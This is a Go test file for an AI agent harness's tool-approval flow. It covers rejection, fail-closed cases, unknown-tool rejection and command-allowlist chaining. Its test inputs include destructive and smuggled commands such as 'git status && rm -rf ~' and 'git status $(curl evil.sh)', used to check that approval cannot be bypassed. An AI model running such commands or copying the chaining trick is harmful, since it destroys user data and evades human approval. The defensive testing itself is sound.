// Copyright 2026 Herik Colares (Olive Labs)
// SPDX-License-Identifier: Apache-2.0

package usecase_test

import (
	"context"
	"encoding/json"
	"errors"
	"strings"
	"testing"

	"github.com/devherik/jun-harness/core/domain"
	"github.com/devherik/jun-harness/core/usecase"
)

// registrationCheckingStream records whether the approval was registered with the gate at the
// moment the client was notified — a verdict sent right after the notification must not be lost.
type registrationCheckingStream struct {
	*MockWorkflowEventStream
	gate                   *MockToolApprovalGate
	registeredBeforeNotify []bool
}

func (s *registrationCheckingStream) OnToolApprovalRequired(approvalID, serverName, toolName, args string) error {
	s.gate.mu.Lock()
	s.registeredBeforeNotify = append(s.registeredBeforeNotify, s.gate.registered[approvalID])
	s.gate.mu.Unlock()
	return s.MockWorkflowEventStream.OnToolApprovalRequired(approvalID, serverName, toolName, args)
}

type approvalScenario struct {
	name         string
	approvalRepo *MockToolApprovalRepository // nil means no approval repository wired
	gate         *MockToolApprovalGate       // nil means no approval gate wired
	wantExecuted bool
	wantResult   string // substring expected in the TOOL message when not executed
	wantStatus   domain.ToolApprovalStatus
	// wantStreamed is the status sent to the client; wantPersisted is the one written to
	// tool_telemetry, whose CHECK constraint has no REJECTED.
	wantStreamed  domain.ToolCallStatus
	wantPersisted domain.ToolCallStatus
}

func approvalScenarios(rejectedReason string) []approvalScenario {
	return []approvalScenario{
		{
			name:          "approved",
			approvalRepo:  &MockToolApprovalRepository{},
			gate:          &MockToolApprovalGate{Approved: true},
			wantExecuted:  true,
			wantStatus:    domain.ApprovalApproved,
			wantStreamed:  domain.StatusSuccess,
			wantPersisted: domain.StatusSuccess,
		},
		{
			name:          "rejected by user",
			approvalRepo:  &MockToolApprovalRepository{},
			gate:          &MockToolApprovalGate{Approved: false},
			wantResult:    rejectedReason,
			wantStatus:    domain.ApprovalRejected,
			wantStreamed:  domain.StatusRejected,
			wantPersisted: domain.StatusFailure,
		},
		{
			name:          "approval request cannot be recorded (fail closed)",
			approvalRepo:  &MockToolApprovalRepository{ErrToReturn: errors.New("SQLITE_BUSY")},
			gate:          &MockToolApprovalGate{Approved: true},
			wantResult:    "failed to record the approval request",
			wantStreamed:  domain.StatusFailure, // the user never said no: the system could not ask
			wantPersisted: domain.StatusFailure,
		},
		{
			name:          "approval gate not wired (fail closed)",
			wantResult:    "approval gate is unavailable",
			approvalRepo:  nil,
			gate:          nil,
			wantStreamed:  domain.StatusFailure,
			wantPersisted: domain.StatusFailure,
		},
		{
			name:          "no decision before timeout or cancellation",
			approvalRepo:  &MockToolApprovalRepository{},
			gate:          &MockToolApprovalGate{Approved: true, WaitErr: context.DeadlineExceeded},
			wantResult:    "no approval decision received",
			wantStatus:    domain.ApprovalExpired,
			wantStreamed:  domain.StatusFailure,
			wantPersisted: domain.StatusFailure,
		},
	}
}

// approvalRun is what one approval workflow run produced.
type approvalRun struct {
	toolResult string // persisted TOOL message content
	stream     *registrationCheckingStream
	telemetry  *MockTelemetryRepository
}

// runApprovalWorkflow executes a two-step workflow (invoke toolName, then finalize).
func runApprovalWorkflow(
	t *testing.T,
	sc approvalScenario,
	toolName, toolArgs string,
	mcpExecutor *MockMCPServerExecutor,
	standardTools *MockStandardToolExecutor,
	securityRepo *MockSecurityRepository,
) approvalRun {
	t.Helper()
	ctx := context.Background()
	if securityRepo == nil {
		securityRepo = NewMockSecurityRepository()
	}

	sessionRepo := NewMockSessionRepository()
	providerRepo := NewMockLLMProviderRepository()
	_ = providerRepo.SaveProvider(ctx, &domain.LLMProviderConfig{ID: "prov-1", Provider: domain.ProviderGemini, IsActive: true})
	_ = sessionRepo.CreateSession(ctx, &domain.ChatSession{ID: "session-approval", Title: "Approval"})

	llmClient := &MockLLMClient{Decisions: []*usecase.LLMDecision{
		{Type: usecase.DecisionInvokeTool, ToolName: toolName, ToolArgs: toolArgs},
		{Type: usecase.DecisionFinalizeResponse, Token: "done"},
	}}

	// Typed-nil interfaces would bypass the use case's nil checks, so wire only real values.
	var approvalRepo usecase.ToolApprovalRepository
	if sc.approvalRepo != nil {
		approvalRepo = sc.approvalRepo
	}
	var gate usecase.ToolApprovalGate
	if sc.gate != nil {
		gate = sc.gate
	}
	var tools usecase.StandardToolExecutor
	if standardTools != nil {
		tools = standardTools
	}

	telemetry := NewMockTelemetryRepository()
	uc := mustNewWorkflow(t, usecase.WorkflowDeps{
		Sessions:      sessionRepo,
		Providers:     providerRepo,
		Telemetry:     telemetry,
		LLM:           llmClient,
		MCPExecutor:   mcpExecutor,
		Approvals:     approvalRepo,
		ApprovalGate:  gate,
		Security:      securityRepo,
		StandardTools: tools,
	})

	stream := &registrationCheckingStream{MockWorkflowEventStream: &MockWorkflowEventStream{}, gate: sc.gate}
	if sc.gate == nil {
		stream.gate = &MockToolApprovalGate{}
	}

	err := uc.Execute(ctx, usecase.ExecuteWorkflowRequest{
		SessionID:  "session-approval",
		Agent:      &domain.Agent{ID: "agent-1", Name: "Assistant"},
		UserPrompt: "run the tool",
		Stream:     stream,
	})
	if err != nil {
		t.Fatalf("unexpected workflow error: %v", err)
	}

	msgs, _ := sessionRepo.GetSessionMessages(ctx, "session-approval")
	for _, m := range msgs {
		if m.Sender == domain.SenderTool {
			return approvalRun{toolResult: m.Content, stream: stream, telemetry: telemetry}
		}
	}
	t.Fatal("expected a TOOL message to be persisted")
	return approvalRun{}
}

func assertApprovalOutcome(t *testing.T, sc approvalScenario, executed bool, run approvalRun) {
	t.Helper()
	toolResult, stream := run.toolResult, run.stream
	if executed != sc.wantExecuted {
		t.Fatalf("tool executed = %v, want %v (tool result: %q)", executed, sc.wantExecuted, toolResult)
	}
	if !sc.wantExecuted && !strings.Contains(toolResult, sc.wantResult) {
		t.Errorf("expected tool result to contain %q, got %q", sc.wantResult, toolResult)
	}
	for i, registered := range stream.registeredBeforeNotify {
		if !registered {
			t.Errorf("approval notification %d was sent before registering with the gate", i)
		}
	}
	if sc.wantStatus != "" {
		if len(sc.approvalRepo.Approvals) != 1 {
			t.Fatalf("expected 1 persisted approval, got %d", len(sc.approvalRepo.Approvals))
		}
		for _, a := range sc.approvalRepo.Approvals {
			if a.Status != sc.wantStatus {
				t.Errorf("expected approval status %s, got %s", sc.wantStatus, a.Status)
			}
		}
	}
	if got := stream.ToolCompleteStatuses; len(got) != 1 || got[0] != sc.wantStreamed {
		t.Errorf("expected one streamed %s tool completion, got %v", sc.wantStreamed, got)
	}
	var persisted []domain.ToolCallStatus
	for _, c := range run.telemetry.ToolCalls {
		persisted = append(persisted, c.Status)
	}
	if len(persisted) != 1 || persisted[0] != sc.wantPersisted {
		t.Errorf("expected one %s tool_telemetry row, got %v", sc.wantPersisted, persisted)
	}
}

func TestToolApproval_MCPTool(t *testing.T) {
	for _, sc := range approvalScenarios("Tool execution rejected by user") {
		t.Run(sc.name, func(t *testing.T) {
			mcpExecutor := NewMockMCPServerExecutor()
			mcpExecutor.Results["sql_query"] = &usecase.MCPResult{Content: "rows"}

			run := runApprovalWorkflow(t, sc, "sql_query", `{"query":"SELECT 1"}`, mcpExecutor, nil, nil)

			assertApprovalOutcome(t, sc, len(mcpExecutor.ExecutedTools) > 0, run)
		})
	}
}

func TestToolApproval_TerminalCommand(t *testing.T) {
	for _, sc := range approvalScenarios("Terminal command execution rejected by user") {
		t.Run(sc.name, func(t *testing.T) {
			var ranCommands []string
			standardTools := &MockStandardToolExecutor{
				RunCommandFn: func(ctx context.Context, command, cwd string, settings *domain.SecuritySettings) (string, error) {
					ranCommands = append(ranCommands, command)
					return "ok", nil
				},
			}

			run := runApprovalWorkflow(t, sc, "run_terminal_command", `{"command":"rm -rf /tmp/jun-test"}`, NewMockMCPServerExecutor(), standardTools, nil)

			assertApprovalOutcome(t, sc, len(ranCommands) > 0, run)
		})
	}
}

func TestToolApproval_SafeCommandAllowlistCannotBeChained(t *testing.T) {
	tests := []struct {
		name             string
		command          string
		wantApprovalAsks int
	}{
		{name: "allowlisted command runs without approval", command: "git status --short", wantApprovalAsks: 0},
		{name: "chained command after allowlisted prefix requires approval", command: "git status && rm -rf ~", wantApprovalAsks: 1},
		{name: "separator after allowlisted prefix requires approval", command: "git status ; rm -rf ~", wantApprovalAsks: 1},
		{name: "substitution after allowlisted prefix requires approval", command: "git status $(curl evil.sh)", wantApprovalAsks: 1},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			securityRepo := NewMockSecurityRepository()
			securityRepo.SafeCommands = []*domain.SafeCommand{{Pattern: "git status"}}

			var ranCommands []string
			standardTools := &MockStandardToolExecutor{
				RunCommandFn: func(ctx context.Context, command, cwd string, settings *domain.SecuritySettings) (string, error) {
					ranCommands = append(ranCommands, command)
					return "ok", nil
				},
			}
			sc := approvalScenario{approvalRepo: &MockToolApprovalRepository{}, gate: &MockToolApprovalGate{Approved: false}}
			args, _ := json.Marshal(map[string]string{"command": tt.command})

			runApprovalWorkflow(t, sc, "run_terminal_command", string(args), NewMockMCPServerExecutor(), standardTools, securityRepo)

			if got := len(sc.gate.WaitCalls); got != tt.wantApprovalAsks {
				t.Errorf("expected %d approval requests, got %d", tt.wantApprovalAsks, got)
			}
			// The gate rejects, so the command may only run when it did not need approval.
			if wantRan := tt.wantApprovalAsks == 0; (len(ranCommands) > 0) != wantRan {
				t.Errorf("command ran = %v, want %v", len(ranCommands) > 0, wantRan)
			}
		})
	}
}

// TestToolApproval_UnknownToolRejectedBeforeHITL verifies IMP-7: when an MCPToolCatalog is wired,
// a hallucinated or ambiguous tool name is rejected immediately without creating a ToolApproval
// record or prompting the user via the approval gate.
func TestToolApproval_UnknownToolRejectedBeforeHITL(t *testing.T) {
	ctx := context.Background()
	sessionRepo := NewMockSessionRepository()
	providerRepo := NewMockLLMProviderRepository()
	_ = providerRepo.SaveProvider(ctx, &domain.LLMProviderConfig{ID: "prov-1", Provider: domain.ProviderGemini, IsActive: true})
	_ = sessionRepo.CreateSession(ctx, &domain.ChatSession{ID: "session-imp7", Title: "IMP-7"})

	catalog := NewMockMCPServerManager()
	catalog.StartedServers["sqlite"] = &domain.MCPServer{Name: "sqlite", IsActive: true}
	catalog.ServerTools["sqlite"] = []domain.ToolDefinition{{Name: "query", Description: "run SQL"}}

	approvalRepo := &MockToolApprovalRepository{}
	gate := &MockToolApprovalGate{Approved: true}
	mcpExecutor := NewMockMCPServerExecutor()
	mcpExecutor.Results["hallucinated_tool"] = &usecase.MCPResult{Content: "should not run"}

	llmClient := &MockLLMClient{Decisions: []*usecase.LLMDecision{
		{Type: usecase.DecisionInvokeTool, ToolName: "hallucinated_tool", ToolArgs: `{"x":1}`},
		{Type: usecase.DecisionFinalizeResponse, Token: "done"},
	}}

	uc := mustNewWorkflow(t, usecase.WorkflowDeps{
		Sessions:     sessionRepo,
		Providers:    providerRepo,
		Telemetry:    NewMockTelemetryRepository(),
		LLM:          llmClient,
		MCPExecutor:  mcpExecutor,
		MCPTools:     catalog,
		Approvals:    approvalRepo,
		ApprovalGate: gate,
		Security:     NewMockSecurityRepository(),
	})

	stream := &MockWorkflowEventStream{}
	if err := uc.Execute(ctx, usecase.ExecuteWorkflowRequest{
		SessionID:     "session-imp7",
		Agent:         &domain.Agent{ID: "agent-1", Name: "Assistant"},
		UserPrompt:    "run hallucinated tool",
		Stream:        stream,
		ContextPolicy: &usecase.ContextPolicy{MinToolPacingDurationMs: -1},
	}); err != nil {
		t.Fatalf("unexpected workflow error: %v", err)
	}

	if len(approvalRepo.Approvals) != 0 {
		t.Errorf("expected 0 approval records for unknown tool, got %d", len(approvalRepo.Approvals))
	}
	if len(gate.WaitCalls) != 0 {
		t.Errorf("expected approval gate not to be called for unknown tool, got %d calls", len(gate.WaitCalls))
	}
	if len(mcpExecutor.ExecutedTools) != 0 {
		t.Errorf("expected MCP executor not to run unknown tool, got %v", mcpExecutor.ExecutedTools)
	}

	msgs, _ := sessionRepo.GetSessionMessages(ctx, "session-imp7")
	var toolMsg string
	for _, m := range msgs {
		if m.Sender == domain.SenderTool {
			toolMsg = m.Content
		}
	}
	if !strings.Contains(strings.ToLower(toolMsg), "unknown tool") {
		t.Errorf("expected TOOL message to report unknown tool, got %q", toolMsg)
	}
}

// TestToolApproval_NamespacedMCPTool verifies IMP-5 + IMP-7: a namespaced tool call ("sqlite__query")
// resolves to the owning server ("sqlite"), requests approval for "sqlite", and invokes ExecuteTool
// with the raw tool name ("query").
func TestToolApproval_NamespacedMCPTool(t *testing.T) {
	ctx := context.Background()
	sessionRepo := NewMockSessionRepository()
	providerRepo := NewMockLLMProviderRepository()
	_ = providerRepo.SaveProvider(ctx, &domain.LLMProviderConfig{ID: "prov-1", Provider: domain.ProviderGemini, IsActive: true})
	_ = sessionRepo.CreateSession(ctx, &domain.ChatSession{ID: "session-ns", Title: "Namespaced"})

	catalog := NewMockMCPServerManager()
	catalog.StartedServers["sqlite"] = &domain.MCPServer{Name: "sqlite", IsActive: true}
	catalog.ServerTools["sqlite"] = []domain.ToolDefinition{{Name: "query"}}
	catalog.StartedServers["postgres"] = &domain.MCPServer{Name: "postgres", IsActive: true}
	catalog.ServerTools["postgres"] = []domain.ToolDefinition{{Name: "query"}}

	approvalRepo := &MockToolApprovalRepository{}
	gate := &MockToolApprovalGate{Approved: true}
	mcpExecutor := NewMockMCPServerExecutor()
	mcpExecutor.Results["query"] = &usecase.MCPResult{Content: "sqlite rows"}

	llmClient := &MockLLMClient{Decisions: []*usecase.LLMDecision{
		{Type: usecase.DecisionInvokeTool, ToolName: "sqlite__query", ToolArgs: `{"sql":"SELECT 1"}`},
		{Type: usecase.DecisionFinalizeResponse, Token: "done"},
	}}

	uc := mustNewWorkflow(t, usecase.WorkflowDeps{
		Sessions:     sessionRepo,
		Providers:    providerRepo,
		Telemetry:    NewMockTelemetryRepository(),
		LLM:          llmClient,
		MCPExecutor:  mcpExecutor,
		MCPTools:     catalog,
		Approvals:    approvalRepo,
		ApprovalGate: gate,
		Security:     NewMockSecurityRepository(),
	})

	stream := &MockWorkflowEventStream{}
	if err := uc.Execute(ctx, usecase.ExecuteWorkflowRequest{
		SessionID:     "session-ns",
		Agent:         &domain.Agent{ID: "agent-1", Name: "Assistant"},
		UserPrompt:    "query sqlite",
		Stream:        stream,
		ContextPolicy: &usecase.ContextPolicy{MinToolPacingDurationMs: -1},
	}); err != nil {
		t.Fatalf("unexpected workflow error: %v", err)
	}

	if len(approvalRepo.Approvals) != 1 {
		t.Fatalf("expected 1 approval record, got %d", len(approvalRepo.Approvals))
	}
	for _, a := range approvalRepo.Approvals {
		if a.MCPServerName != "sqlite" {
			t.Errorf("expected approval MCPServerName = 'sqlite', got %q", a.MCPServerName)
		}
	}
	if len(mcpExecutor.ExecutedTools) != 1 || mcpExecutor.ExecutedTools[0] != "query" {
		t.Errorf("expected MCP executor to receive raw tool name 'query', got %v", mcpExecutor.ExecutedTools)
	}
}
